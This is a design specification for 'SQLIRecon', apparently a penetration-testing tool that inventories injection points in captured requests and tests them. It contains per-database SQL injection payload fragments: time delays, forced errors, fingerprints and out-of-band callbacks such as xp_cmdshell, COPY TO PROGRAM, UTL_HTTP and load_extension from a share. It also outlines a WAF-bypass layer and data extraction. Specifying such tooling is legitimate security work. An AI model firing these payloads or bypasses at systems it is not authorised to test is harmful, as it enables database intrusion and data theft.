# SQLIRecon — Specification

Status: agreed 2026-12-18. Two-phase SQL injection recon framework.

- **Phase 1 — Point inventory** (zero payloads): parse captured requests / URLs into a list of
  injection points, each with a complete replayable request template.
- **Phase 2 — Injection** (gated ladder): test points with a per-point decision ladder, per-DBMS
  payload tables, context adapters, WAF handling, and evidence-gated confirmation.

Design principles:

1. **Context first.** Never run payloads without an inventory of where the payload goes and the
   full request that reaches it.
2. **No spraying.** A per-point decision ladder — stop at the first positive. A clean point costs
   ~6–8 requests, not hundreds.
3. **Mechanism-first (Rule 53).** Every payload carries its assumption, mechanism, precondition.
4. **Evidence-gated (Gate 0).** Confirmed = OOB callback, reproduced time delay, or a
   boolean/error differential passing its own control. Error-message change alone is not enough.
5. **Tag, don't filter.** Every observed parameter is a candidate. Boring-looking values
   (`0`/`1`, enum, toggle) are still candidates.
6. **Synthetic is marked.** Anything not captured in traffic carries `synthetic: true`.

---

## 1. Phase 1 — Point Inventory

### 1.1 Inputs

| Flag | Meaning |
|---|---|
| `--urls FILE` | Flat URL list (one per line; `#` comments). URL-derived points only (query/path). |
| `--burp FILE` | Burp Suite sitemap XML export. Full captured requests (method, headers, cookies, body) + responses for passive hints. |
| `--custom-params "a,b"` / `--custom-params-file FILE` | Manually filtered parameter names (e.g. Arjun output). Added as extra params, query + body only, every request. |
| `--header "Name: Value"` (repeatable) | Extra header (auth token, CSRF header). Merged into generated requests. |
| `--cookie "a=b; c=d"` | Convenience shorthand for the Cookie header. Merged into generated requests. |
| `--headers-file FILE` | One `Name: Value` per line. |
| `--scope HOST` (repeatable) | Only keep requests whose host matches (exact or subdomain). |
| `--recon-dir DIR` | Optional: scan existing recon notes (e.g. `tech-stack.md`) for DBMS keywords. |
| `--no-wordlist` | Disable built-in wordlist param guessing. |
| `--wordlist FILE` | Replace/extend the built-in wordlist. |
| `--no-variants` | Disable synthetic variant expansion. |
| `--out-dir DIR` | Output directory (default `.`) |
| `--proxy URL` | Route all HTTP through a proxy (e.g. Burp `http://127.0.0.1:8080`). |
| `--delay SEC` / `--rps N` / `--threads N` | Pacing and concurrency. Timing stage is serial only. |
| `--exclude-regex RE` | Skip URLs matching a regex (logout/destructive endpoints by default). |
| `--dbms-hint ENGINE` | Manual override hint (e.g. `oracle`). |

Outputs (Phase 1): `points.jsonl` + `points.md` (and optional `requests.jsonl`).

### 1.2 Request context model

`RequestContext`: `id, source, method, url, headers[[name,value],…], body, content_type,
response_status, response_headers, response_body`.

`Point`:

```json
{
  "id": "pt_...",
  "request_id": "req_...",
  "origin": "observed | variant | custom_param | wordlist | header_added",
  "position": "query | path_segment | header | header_added | host_header | cookie | post_form | multipart | multipart_filename | json_value | json_key | xml_text | xml_attr | graphql_var | graphql_arg",
  "param_path": "…",
  "original_value": "…",
  "tags": ["…"],
  "synthetic": false,
  "template": {
    "method": "POST",
    "url": "https://example.com/path?q={{PAYLOAD}}",
    "headers": [["Content-Type", "application/json"], ["Cookie", "sess={{PAYLOAD}}"]],
    "body": "{\"a\":\"{{PAYLOAD}}\"}"
  }
}
```

The template is the whole request with exactly one `{{PAYLOAD}}` placeholder. Rendering
(Phase 2) substitutes the payload with position-appropriate escaping: percent-encode for
query/path, `quote_plus` for form, JSON-escape for JSON/GraphQL, XML-escape for XML, raw for
headers/cookies/multipart.

### 1.3 Positions

| Position | What is replaced | Notes |
|---|---|---|
| `query` | one query-string param value | + `param_path` name (duplicate names get `[i]`) |
| `path_segment` | one path segment (mid-path) | also slug-embedded number (`faq-6.html` → `faq-{{PAYLOAD}}.html`) |
| `header` | an observed header's value | skips structural headers: content-length, host, cookie, connection, accept-encoding, transfer-encoding |
| `header_added` | a new header added if absent | fixed list: X-Forwarded-For, X-Forwarded-Host, X-Forwarded-Proto, X-Real-IP, X-Client-IP, X-Originating-IP, True-Client-IP, X-Remote-IP |
| `host_header` | Host header value | |
| `cookie` | **every** cookie separately (all cookies, any count) | parse Cookie header on `;` |
| `post_form` | one `application/x-www-form-urlencoded` field value | |
| `multipart` | one multipart text field value | |
| `multipart_filename` | the `filename` in a multipart part | |
| `json_value` | one JSON scalar, recursive, arrays element-by-element | paths like `a.b`, `tags[0]` |
| `json_key` | a JSON key name itself | rename key to placeholder |
| `xml_text` / `xml_attr` | XML element text / attribute value | element path in `param_path` |
| `graphql_var` | GraphQL `variables` value | JSON path under variables |
| `graphql_arg` | inline GraphQL argument literal | |
| extra params | `custom_param` / `wordlist` names | see §1.4 |

Formats parsed: `application/x-www-form-urlencoded`, `application/json` (+ `+json`),
`multipart/form-data`, `application/xml` / `text/xml` / `application/soap+xml`.

### 1.4 Custom params and wordlist guessing

- **Custom params** (`--custom-params`): names from manual filtering / Arjun. Added as extra
  param to **query** and **body** only (never headers/cookies/path).
- **Wordlist guessing** (built-in, on by default):
  - `wordlists/params_default.txt` — merged from:
    - `~/.gf/sqli.json` (gf pattern, coffinxp/GFpattren) — 64 param names
    - hunt-sqli skill's URL-pattern list + Source Discovery param names — union ≈ 73 names
  - `--no-wordlist` disables; `--wordlist` replaces/extends.
- Placement rules per request:
  - Query: append `name={{PAYLOAD}}` (skip if name already present in query).
  - Request has parseable body: add field at top-level of its encoding (JSON key, form field,
    multipart field, XML child).
  - **No body + state-changing method (POST/PUT/PATCH/DELETE):** synthesize a body in
    `application/json`, `application/x-www-form-urlencoded`, `multipart/form-data`,
    `application/xml` and add the extra param there, **as well as** the query guesses.
  - No body + GET: query guesses only (synthetic method variants add bodies separately).

### 1.5 Synthetic variants (if `--no-variants` not given)

- **Method variants**: GET ↔ POST/PUT/PATCH. A GET request with query params gets body-carrying
  variants (same fields, in each content-type); a body-carrying request gets a GET variant with
  top-level body fields moved to the query string, and sibling body-method variants.
- **Content-type re-encodings**: same top-level fields re-sent as form ↔ JSON ↔ multipart ↔ XML.
- All marked `origin: variant`, `synthetic: true`.

### 1.6 Tags

Advisory tags (never a filter): `email_like`, `id_like`, `enum_or_bool`, `identifier_param`
(sort/order/column/field/filter/direction/limit/offset/where/group/select/query/keyword/search),
`token_like`, `csrf`, `path_param_likely` / `path_static`, `infra_cookie`, `extra_param`,
`header`, `cookie`, `form`, `json`, `xml`, `graphql`, `multipart`.

### 1.7 Passive DBMS hints

- Built-in: scan captured response headers/cookies/error bodies for DBMS/framework keywords →
  ranked `dbms_hints` list (`order` + `evidence`). Hints only rank; they never decide.
- `--recon-dir`: scan recon notes (`tech-stack.md` etc.) for DBMS keywords, merge into ranking.
- Active oracle-based identification (Phase 2 §2.3) is authoritative.

### 1.8 Output

- `points.jsonl` — machine list, one Point per line.
- `points.md` — agent-reviewable markdown: header per request (method, URL, source, content-type),
  a table of points (id, position, param path, original value, tags, origin), and each point's
  template request in a code block.
- `requests.jsonl` — RequestContext list (optional, for cross-checking).

---

## 2. Phase 2 — Injection

### 2.1 Per-point decision ladder

| Stage | Test | Confirmation |
|---|---|---|
| 0 | Baseline: 2–3 clean requests | status, length/hash, content-type, latency + jitter recorded |
| 1 | Error-based context break: context-appropriate quote (probe `'` and `"` separately; backtick; `%'` for LIKE; `)`) | DB error signature match (gf `sqli-error` regexes), then break-and-repair; doubled-quote control (`zz''zz`), `%`/`\` control; JSON-shape populated→empty check |
| 2 | Boolean differential: `1=1` vs `1=2` (safe-OR variants) | clean content/status/shape diff → oracle |
| 3 | Forced-error oracle: `CASE WHEN (1=1) THEN <error> ELSE <safe> END` (5 engine forms) | 500-on-true / 200-on-false when content diff suppressed |
| 4 | Time-based blind: one canonical delay payload per DBMS | delta clears baseline+jitter, reproduced, 2× check; isolated (serial) |
| 5 | OOB confirmation: per-DBMS callback, unique per-request hostname | one callback = definitive; only after reachability shown |
| — | Extraction (separate, opt-in, after confirmation) | UNION/column-count, EXTRACTVALUE, char-by-char, file read… |

Stop at the first positive. Evidence captured at the moment of confirmation.

### 2.2 DBMS coverage and primitives

Relational: **MySQL, PostgreSQL, MSSQL, Oracle, SQLite**. Also in scope:
**NoSQL/MongoDB** and **cloud DW (BigQuery / Snowflake / Redshift)**.

| DBMS | Time | Forced-error | Fingerprint | OOB |
|---|---|---|---|---|
| MySQL | `SLEEP(5)` / `BENCHMARK` | `IF(1=1,(SELECT table_name FROM information_schema.tables),1)` | `'foo' 'bar' = 'foobar'` | `LOAD_FILE(CONCAT('\\\\',…,'.<id>.host\\share'))` |
| PostgreSQL | `pg_sleep(5)` subquery-wrapped | `CASE WHEN (1=1) THEN CAST(1/0 AS INTEGER) ELSE 1 END` | `TO_HEX(1) = '1'` | `dblink_connect(...)` / `COPY … TO PROGRAM` |
| MSSQL | `WAITFOR DELAY '0:0:5'` | `CASE WHEN (1=1) THEN 1/0 ELSE 1 END` | `DATALENGTH('foo') = 3` | `xp_dirtree` / `xp_cmdshell 'nslookup …'` |
| Oracle | `DBMS_PIPE.RECEIVE_MESSAGE(…,5)` | `CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '1' END FROM dual` | `LENGTHB('foo') = '3'` | `UTL_HTTP.REQUEST(…)` / `UTL_INADDR.GET_HOST_ADDRESS(…)` |
| SQLite | heavy query `RANDOMBLOB(…)` | `CASE WHEN (1=1) THEN load_extension(1) ELSE 1 END` | `GLOB('foo*','foobar') = 1` | `load_extension('\\<id>.host\share\evil')` |
| MongoDB | `$where` / `$function` delay | — | operator-probe | — |
| BigQuery/Snowflake/Redshift | scripting: `IF … ASSERT FALSE`; Redshift `pg_sleep` | `RAISE USING MESSAGE = …` | dialect error text (`Unclosed string literal`) | — |

DBMS quirks kept as preconditions: Oracle needs `FROM dual`; PostgreSQL `pg_sleep` needs the
subquery wrapper (+ `''||…||'` concat form); MSSQL inverted-polarity stacked multi-result-set
oracle; MySQL `/*!50000*/` version comments; SQLite has no sleep; NoSQL `$where`/`$regex`/`$ne`
JSON body and `param[$ne]` query-string forms; cloud-DW scripting constructs are thin on
`UNION`/`SELECT` blacklists.

### 2.3 DBMS identification

1. **Passive hints** — built-in (response headers, cookies, stack traces, error pages) + optional
   `--recon-dir` notes → ordered candidate list, reasons recorded. Hints only rank.
2. **Active, oracle-driven:**
   - error signature → DBMS named directly from `gf sqli-error` signatures;
   - boolean oracle → 5-engine boolean-elimination fingerprint payloads, stop at first TRUE;
   - time oracle → canonical time payload per engine in candidate order;
   - forced-error oracle → whichever engine row flips the status.
3. No oracle → no DBMS guess, point marked `no signal`.

### 2.4 Context adapters

Payload = (context × DBMS × stage) template rendered in code. Adapter supplies: quote char,
comment/terminator variants (`-- -`, `#`, `--`, `))--`, `;%00`), repair operators (MySQL `' '`,
PG/Oracle `'||'`, MSSQL `'+'`), and special contexts (LIKE `%…%` needs `%'` close; identifier
`sort`/`column` → `CAST(...)`, subquery; JSON key/PHP array key → payload is the key; path /
header / cookie contexts).

### 2.5 WAF 403 and the bypass layer

- Distinguish **real WAF block 403** (not a challenge page, not a generic block before any
  signal).
- On a WAF block: the point goes through the **bypass layer** — comment-splitting, case
  variation, encoding, equivalent-function substitution (RTFM table), method swap, body-size
  padding, etc.
- Bypass positive → normal confirmation path continues.
- Bypass still no positive → record in **`blocked-review.md`**: payloads tried, bypass variants
  tried, responses, whether a signal existed before the 403. Other points continue.
- A bypass result alone is never a finding — an oracle must still confirm.

### 2.6 Evidence rules

- CONFIRMED: OOB hit, OR delay reproduced (with expected multiple / statistical separation), OR
  boolean/error diff reproduced against its own control.
- SUSPECTED: single timing delta / single unexplained diff.
- Error-message change alone is not sufficient. Break-and-repair is the universal validator.
- Raw request/response evidence saved per confirmed finding and per blocked-review item
  (`--out-dir`).

### 2.7 Phase 2 outputs

- `findings.md` — one section per confirmed finding: DBMS, detection class, payload, evidence,
  template, CONFIRMED/SUSPECTED.
- `blocked-review.md` — WAF-403 points for manual review.
- Evidence directory: raw request/response pairs, timestamped.

---

## 3. Non-functional

- `--proxy` routes traffic through Burp (`http://127.0.0.1:8080`).
- `--scope` filter drops out-of-scope hosts before point creation.
- Rate limiting: `--delay` / `--rps` / `--threads`; timing stage strictly serial.
- Resume: incremental append writes; results survive a crash.
- Skip list: logout/destructive endpoints skipped by default; `--exclude-regex` extends.
- Challenge pages (Cloudflare Turnstile/interstitial) are never auto-solved — stop and report.

## 4. Public-repo hygiene

- `HTTPWORKBENCH_API_KEY` only via env / `.env` (`.env.example`, `.gitignore`).
- MIT LICENSE; README; no target-specific data or real tokens in the repo or examples.
- Attribution for the gf pattern param list (coffinxp/GFpattren) and payload sources.

## 5. Phase 1 status checklist

- [x] Package scaffold (`pyproject.toml`, `sqli_recon/…`, `tests/`)
- [x] Inputs: URL list + Burp sitemap parser (request + response)
- [x] Positions: query, path, header, header_added, host, cookies (all), form, multipart(+filename), JSON value/key, XML text/attr, GraphQL var/arg
- [x] Custom params (query + body; body-less state-changing → synthesized JSON/form/multipart/XML)
- [x] Wordlist guessing (gf sqli + skill params)
- [x] Synthetic variants (method + content-type)
- [x] Scope filter, dedupe, tags
- [x] Passive DBMS hints (+ `--recon-dir`)
- [x] Outputs: points.jsonl, points.md, requests.jsonl

## 6. Phase 2 implementation status

Implemented:

- [x] render layer — position-aware escaping, plus raw JSON-literal substitution for NoSQL operator payloads
- [x] transport — httpx wrapper, `--proxy`, `--delay` / `--rps` pacing, elapsed timing
- [x] baseline — per-request baseline (cached), stability flag, drift stats
- [x] Stage 1 — error probe (`'` / `"` + LIKE `%'` contexts) + signature match + break-and-repair
- [x] doubled-quote / format-gate control (`zz''zz`, `%`, `\` → `FORMAT_GATE` state)
- [x] identifier-context adapters — cast-error oracle probes + identifier time payloads
- [x] LIKE-context close (`%'`) via condition contexts; MySQL XOR polyglot last resort
- [x] Stage 2 — boolean differential (reproduced) + 5-engine blind fingerprint
- [x] Stage 3 — forced-error oracle (5 relational + BigQuery/Redshift/Snowflake scripts)
- [x] Stage 4 — time-based blind (5 relational + Redshift `pg_sleep` + Snowflake `SYSTEM$WAIT`), repeat confirm
- [x] Stage 5 — OOB confirm via HTTP Workbench (`HTTPWORKBENCH_API_KEY`)
- [x] WAF classification (waf / challenge / app-403) + bypass mutation layer + blocked-review
- [x] NoSQL MongoDB JSON-operator probes (reproducible change → SUSPECTED)
- [x] extraction (opt-in `--extract`) — MySQL EXTRACTVALUE: database/version/user/tables
- [x] extraction beyond MySQL — ORDER BY column count; blind char-by-char (boolean + time oracles)
- [x] `--threads` concurrency (ThreadPoolExecutor for point scans)
- [x] sqltimer-parity flags — `--user-agent`, `--debug`, `--stop-first-per-request` (-spm),
      `--neg-drift` / `--pos-drift` / `--max-time` (sleep-multiple drift window),
      `--notify-discord` / `--notify-telegram-token` / `--notify-telegram-chat`
- [x] deeper cloud-DW — BigQuery heavy-query time, Snowflake `SYSTEM$WAIT`, Redshift `pg_sleep`,
      BigQuery ASSERT, plus `CLOUD_DW_PROBES` (RAISE / EXECUTE IMMEDIATE / SYSTEM$*)
- [x] reporting — findings.md, blocked-review.md, scan-results.jsonl, evidence/

Still open:

- [ ] UNION data extraction beyond column count (currently column count only)
- [ ] deeper cloud-DW constructs (RAISE read channel / EXECUTE IMMEDIATE) not yet wired into the ladder
